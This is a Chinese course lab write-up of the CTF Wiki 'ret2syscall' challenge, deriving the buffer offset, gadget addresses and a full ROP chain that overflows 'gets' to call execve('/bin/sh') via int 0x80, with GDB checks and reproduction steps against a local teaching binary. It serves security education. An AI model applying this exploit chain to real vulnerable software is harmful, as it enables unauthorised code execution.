# ret2syscall 阶段 3 分析

本文记录课程实验 2A 阶段 3 的本地分析与复现。题目来自 CTF Wiki 基础 ROP
页面使用的 `bamboofox-ret2syscall`，与课件第 31-38 页展示的程序一致。

**结论**：程序没有 `system()` 的可直接调用代码路径，但 `.rodata` 中有
`"/bin/sh"`。用 `gets` 覆盖返回地址，依次执行 `pop eax; ret`、
`pop edx; pop ecx; pop ebx; ret` 和 `int 0x80`，把
`eax=0xb, ebx="/bin/sh", ecx=0, edx=0` 组织成 `execve("/bin/sh", NULL, NULL)`，
即可直接进入内核系统调用。实际验证：连续 5 次得到 `STAGE3_OK_42`。

## 1. 题目获取与校验

| 项目 | 内容 |
| --- | --- |
| 题目 | CTF Wiki 基础 ROP 示例 `bamboofox-ret2syscall` |
| 来源仓库 | <https://github.com/ctf-wiki/ctf-challenges> |
| 来源提交 | `18d67d158d0729fca20597723c763f475f7968cd`（master，2025-05-01） |
| 源文件路径 | `pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall/rop` |
| GitHub blob SHA-1 | `aa9e7ca4b065ca305408ec72a4029a070d8f14d1` |
| 下载日期（UTC） | 2026-11-29 |
| 文件大小 | 735740 字节 |
| SHA-256 | `d0886c2165237b999c74266dae44eeb1e206c7f4deeb25687b20e95b830d86fe` |

本地文件位于 `cases/ret2syscall/target/rop`。上游仓库未声明允许再分发的
许可证，因此该二进制不提交到本仓库，`target/` 已在 `.gitignore` 中忽略。

获取与校验（在项目根目录执行）：

```bash
mkdir -p cases/ret2syscall/target
curl -L -o cases/ret2syscall/target/rop \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall/rop
chmod +x cases/ret2syscall/target/rop
sha256sum cases/ret2syscall/target/rop
# 应输出 d0886c2165237b999c74266dae44eeb1e206c7f4deeb25687b20e95b830d86fe
```

用 `git hash-object` 核对下载内容与上游 blob 一致：

```text
aa9e7ca4b065ca305408ec72a4029a070d8f14d1
```

## 2. 文件与架构

```text
ELF 32-bit LSB executable, Intel i386, version 1 (GNU/Linux),
statically linked, for GNU/Linux 2.6.24,
BuildID[sha1]=2bff0285c2706a147e7b150493950de98f182b78,
with debug_info, not stripped
```

- 32 位 i386，**静态链接**：运行时不需要 32 位 libc 共享库，代码地址固定。
- 未去除符号表，`main` 等符号可直接读取。
- 运行时环境：WSL2 / Ubuntu 22.04.5，内核
  `6.6.87.2-microsoft-standard-WSL2`，GDB 12.1。
- 程序中可以找到 `gets`（`_IO_gets`，`0x0804f650`），但**没有
  `system` 或 `execve` 函数符号**，与课件“没有 system 函数”的描述一致。

## 3. 保护机制

`checksec`（pwntools 4.15.1）实际输出：

```text
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
Debuginfo:  Yes
```

程序头（`readelf -lW`）：

```text
LOAD      0x000000 0x08048000 0x08048000 0x0a07d9 0x0a07d9 R E 0x1000
LOAD      0x0a0f44 0x080e9f44 0x080e9f44 0x00103c 0x0023c0 RW  0x1000
GNU_STACK 0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
GNU_RELRO 0x0a0f44 0x080e9f44 0x080e9f44 0x0000bc 0x0000bc R   0x1
```

| 保护 | 实际状态 | 对本题的影响 |
| --- | --- | --- |
| RELRO | Partial | 与本题无关；不修改 GOT。 |
| Stack Canary | 未启用 | 覆盖返回地址没有保护值检查。 |
| NX | 已启用 | 数据页不可执行；本题不执行栈/数据，改为复用 `.text` 中的 gadget。 |
| PIE | 未启用 | 主程序代码与 `.rodata` 地址固定，gadget 和 `"/bin/sh"` 可直接写常量。 |
| ASLR | 系统开启（`randomize_va_space = 2`） | 栈地址随机，但本题只使用固定的代码/只读地址和固定偏移，不受影响。 |

`GNU_STACK` 为 `RW`（不可执行），因此不能走 ret2shellcode；但 NX 不能阻止
“把返回地址指向已有代码”的 ROP。

## 4. 系统调用约定与“系统调用 vs C 库函数”

在 i386 Linux 上，系统调用使用 `int 0x80`：

| 寄存器 | 作用 |
| --- | --- |
| `eax` | 系统调用号 |
| `ebx` | 第 1 个参数 |
| `ecx` | 第 2 个参数 |
| `edx` | 第 3 个参数 |
| `esi`、`edi`、`ebp` | 第 4-6 个参数 |

`execve` 的系统调用号是 **11（0xb）**，参数为：

```text
execve(const char *filename, char *const argv[], char *const envp[])
      ebx                    ecx                  edx
```

本题设置 `ebx = 0x080be408`（指向 `"/bin/sh"`）、`ecx = 0`、`edx = 0`，
即 `execve("/bin/sh", NULL, NULL)`。Linux 允许 `argv`/`envp` 为 NULL，
`/bin/sh` 可以正常启动。`execve` 成功后，内核用新程序替换当前进程映像，
不会再返回到 ROP 链。

需要区分：

- `system()` 是 **libc 提供的 C 库函数**，不是系统调用；它内部通常会
  `fork` 并调用 `execve`。课件中“system 系统调用”的说法是课堂简写。
- 本题二进制是静态链接，且没有 `system`/`execve` 符号。ROP 链通过
  `int 0x80` 直接请求内核执行 `execve`，不经过 libc 的 `system` 包装。

## 5. 输入路径、偏移与目标

关键源码（上游 `rop.c`）：

```c
char *shell = "/bin/sh";

int main(void)
{
    setvbuf(stdout, 0LL, 2, 0LL);
    setvbuf(stdin, 0LL, 1, 0LL);

    char buf[100];

    printf("This time, no system() and NO SHELLCODE!!!\n");
    printf("What do you plan to do?\n");
    gets(buf);

    return 0;
}
```

源码中的两个 `printf` 都带换行，GCC 将其优化为 `_IO_puts`
（反汇编 `0x08048e7e`、`0x08048e8a`）；这不影响输入路径与 ROP 链。

`main` 的关键反汇编：

```asm
08048e24 <main>:
 8048e24: 55                    push   ebp
 8048e25: 89 e5                 mov    ebp,esp
 8048e27: 83 e4 f0              and    esp,0xfffffff0
 8048e2a: 83 c4 80              add    esp,0xffffff80
 ...
 8048e8f: 8d 44 24 1c           lea    eax,[esp+0x1c]
 8048e93: 89 04 24              mov    DWORD PTR [esp],eax
 8048e96: e8 b5 67 00 00        call   804f650 <_IO_gets>
 8048e9b: b8 00 00 00 00        mov    eax,0x0
 8048ea0: c9                    leave
 8048ea1: c3                    ret
```

序言与阶段 1、2 相同：入口 `esp` 16 字节对齐，`call main` 后
`esp ≡ 12 (mod 16)`；`push ebp`、`and esp,-16`、`add esp,-0x80` 后
`esp = ebp-0x88`，`s = esp+0x1c = ebp-0x6c`。因此：

- `s` 到保存的 `ebp`：`0x6c`；
- 返回地址在 `ebp+4`，覆盖距离 `0x6c + 4 = 0x70`。

GDB 在 `call gets`（`0x08048e96`）处实测：

```text
s(eax) = 0xffffd2bc
ebp    = 0xffffd328
ebp-s  = 0x6c (108)
return address at 0xffffd32c
```

`"/bin/sh"` 位于 `.rodata` 的 `0x080be408`（文件偏移 `0x76408`）：

```text
80be400 03000000 01000200 2f62696e 2f736800  ......../bin/sh.
```

## 6. Gadget 组织

用 `ROPgadget` 在实际二进制中搜索，并用 `objdump` 逐条核对：

```text
0x080bb196 : pop eax ; ret
0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
0x0806eb6a : pop edx ; ret
0x0806eb91 : pop ecx ; pop ebx ; ret
0x08049421 : int 0x80
```

反汇编：

```asm
080bb196:
 80bb196: 58          pop eax
 80bb197: c3          ret

0806eb90:
 806eb90: 5a          pop edx
 806eb91: 59          pop ecx
 806eb92: 5b          pop ebx
 806eb93: c3          ret

0806eb6a:
 806eb6a: 5a          pop edx
 806eb6b: c3          ret

08049421:
 8049421: cd 80       int 0x80
```

这些 gadget 不一定位于函数入口，而是函数内部（或指令中间）的字节序列；
CPU 可以从任意字节开始解码，所以 `objdump` 从函数开头看不到它们，必须
从 gadget 地址本身反汇编确认。

## 7. ROP 链与栈布局

payload：

```text
偏移 0x00-0x6f   'A' * 0x70              覆盖缓冲区、保存的 ebp
偏移 0x70        p32(0x080bb196)          pop eax ; ret
偏移 0x74        p32(0x0000000b)          eax = 11 (execve)
偏移 0x78        p32(0x0806eb90)          pop edx ; pop ecx ; pop ebx ; ret
偏移 0x7c        p32(0x00000000)          edx = 0
偏移 0x80        p32(0x00000000)          ecx = 0
偏移 0x84        p32(0x080be408)          ebx = "/bin/sh"
偏移 0x88        p32(0x08049421)          int 0x80
```

总长度 `0x8c = 140` 字节。

执行顺序：

1. `main` 的 `ret` 从栈上取出 `0x080bb196`，进入 `pop eax; ret`；
2. `pop eax` 取出 `0xb`，`ret` 取出 `0x0806eb90`；
3. 该 gadget 依次 `pop`：`edx=0`、`ecx=0`、`ebx=0x080be408`，
   然后 `ret` 取出 `0x08049421`；
4. 执行 `int 0x80`：内核按 `eax=0xb` 调用 `execve`，参数为
   `ebx="/bin/sh"`、`ecx=0`、`edx=0`；
5. `execve` 成功后当前进程被 `/bin/sh` 替换。

注意：`pop edx; pop ecx; pop ebx` 的栈值顺序必须是
`edx, ecx, ebx`。如果把 `"/bin/sh"` 放在第一个槽，它会进入 `edx`，
`execve` 的参数就会错误。

课件使用另一组等价 gadget：

```text
pop eax ; ret                -> 0xb
pop ecx ; pop ebx ; ret      -> 0, "/bin/sh"
pop edx ; ret                -> 0
int 0x80
```

两种链都能完成参数设置；本脚本采用合并后的
`pop edx; pop ecx; pop ebx; ret`，少一个 gadget 地址。

## 8. 复现脚本与验证

### 8.1 脚本

`cases/ret2syscall/solve.py`：

- 按上面的顺序拼接 payload；
- 启动本地题目进程，等待 `What do you plan to do?` 后发送；
- `--check` 在发送后等待一小段时间（`--delay`，默认 0.3 秒），
  让程序完成 ROP 并进入 `execve`，再发送
  `echo STAGE3_OK_$((40 + 2))`，核对 `STAGE3_OK_42`。

等待的原因：`gets` 使用 stdio 缓冲，若验证命令与 payload 同时到达，
可能被 `gets` 的输入缓冲预读，`execve` 后的 shell 就收不到这一行；
本阶段 `gets` 之后没有输出可用于同步，因此使用短延时。

运行：

```bash
cd /mnt/d/security-labs/rop-2a-2026
source .venv/bin/activate
python cases/ret2syscall/solve.py --check
```

### 8.2 控制流验证

在 `main` 的 `ret`（`0x08048ea1`）和 `int 0x80`（`0x08049421`）处断下：

```text
before ret: eip=0x8048ea1 esp=0xffffd32c
first gadget on stack = 0x80bb196
Breakpoint 2, 0x08049421 in __libc_setup_tls ()
at int 0x80: eax=0xb ebx=0x80be408 ecx=0x0 edx=0x0
ebx points to: 0x80be408: "/bin/sh"
=> 0x8049421 <__libc_setup_tls+321>: int $0x80
```

证明：

1. 返回地址已被改写为第一个 gadget；
2. 到达 `int 0x80` 时，寄存器正是 `execve` 需要的参数；
3. `ebx` 指向的字符串就是 `/bin/sh`。

### 8.3 实际结果

```text
[*] payload 长度：140 字节
[*] chain: pop eax=0x80bb196, pop edx/ecx/ebx=0x806eb90,
    int 0x80=0x8049421, /bin/sh=0x80be408
[x] Starting local process '.../cases/ret2syscall/target/rop'
[+] 验证通过：execve 启动的 shell 执行了 echo STAGE3_OK_42
```

连续运行 5 次，结果为 5/5 通过。

### 8.4 校验与失败记录

本阶段没有出现运行失败。验证时刻意避免了两类容易出错的地方：

1. **不照抄课件地址**：所有 gadget、`"/bin/sh"` 地址都用实际二进制的
   `ROPgadget`/`objdump`/`ELF.search` 重新确认；结果与课件一致，但依据
   来自本地文件。
2. **核对 pop 顺序**：GDB 在 `int 0x80` 处确认
   `eax=0xb, ebx=0x80be408, ecx=0, edx=0`；若按错误的栈顺序放置
   `"/bin/sh"`，`execve` 会失败。

如果验证命令在 `gets` 读取 payload 之前就到达，可能被 `gets` 的
stdio 缓冲预读，`execve` 后的 shell 收不到该行；`--delay` 调整的是
发送命令的时机，用来避免这种情况。

## 9. 限制与结论失效条件

- 地址和偏移依赖该静态二进制；重新编译、换版本或开启 PIE 后，
  gadget 与 `"/bin/sh"` 地址可能改变。
- gadget 是编译产物中的偶然字节序列；不同编译器/优化选项可能不再
  存在同样的 `pop eax; ret`、`int 0x80`。
- `execve("/bin/sh", NULL, NULL)` 在当前 Linux 上可用；更换内核或
  运行环境时应重新验证，不能把“NULL argv 一定可用”当作所有系统的
  保证。
- NX 会阻止执行栈/数据，但不阻止 ROP；本题的 ROP 链只使用已有代码。
- ASLR 不影响本题，因为不使用栈或 libc 的运行时地址；这不代表 ASLR
  没有开启。
- 获得的是题目进程的本地 shell，权限与启动题目进程的用户相同，不是
  宿主机管理员权限。

## 10. 干净环境的复现步骤

```bash
# 1. 克隆仓库并进入目录
git clone https://github.com/zhangxiaopenpen/rop-2a-2026.git
cd rop-2a-2026

# 2. 建立独立虚拟环境并安装依赖
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt

# 3. 获取题目二进制并校验
mkdir -p cases/ret2syscall/target
curl -L -o cases/ret2syscall/target/rop \
  https://raw.githubusercontent.com/ctf-wiki/ctf-challenges/master/pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall/rop
chmod +x cases/ret2syscall/target/rop
sha256sum cases/ret2syscall/target/rop
# 必须为 d0886c2165237b999c74266dae44eeb1e206c7f4deeb25687b20e95b830d86fe

# 4. 验证
python cases/ret2syscall/solve.py --check
```

## 11. 验收对照

| 阶段 3 验收项 | 对应内容 |
| --- | --- |
| 系统调用约定、寄存器作用 | 第 4 节 |
| 区分系统调用与 C 库函数 | 第 4 节 |
| gadget 的查找与组织方式 | 第 6、7 节 |
| 按执行顺序解释各部分作用 | 第 7 节 |
| 偏移推导与实际验证 | 第 5、8.2 节 |
| 复现脚本只针对本地授权题目 | 第 8.1 节 |
| Git 提交只包含阶段 3 相关文件 | 提交前检查暂存区 |

## 12. 提交记录

- 阶段 3 主体提交：`9268ff6`（新增分析文档、复现脚本、校验和、GDB 脚本与来源记录）。
- 后续文档修正提交：见 `git log --oneline -- cases/ret2syscall`。
- 远端分支：`origin/main`；推送后用
  `git ls-remote origin refs/heads/main` 核对与本地 `HEAD` 一致。

## 参考资料

- 课程课件《实验 2 讲解 2026.pdf》，第 31-38 页。
- CTF Wiki 基础 ROP：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>
- 题目仓库：<https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2syscall/bamboofox-ret2syscall>
- `man 2 execve`、`man 2 syscall`（i386 系统调用约定）。
- 题目源码与参考脚本来自上述仓库（`rop.c`、`exploit.py`）；本文的偏移
  推导、gadget 复核、GDB 验证和脚本为本次实验实际完成。
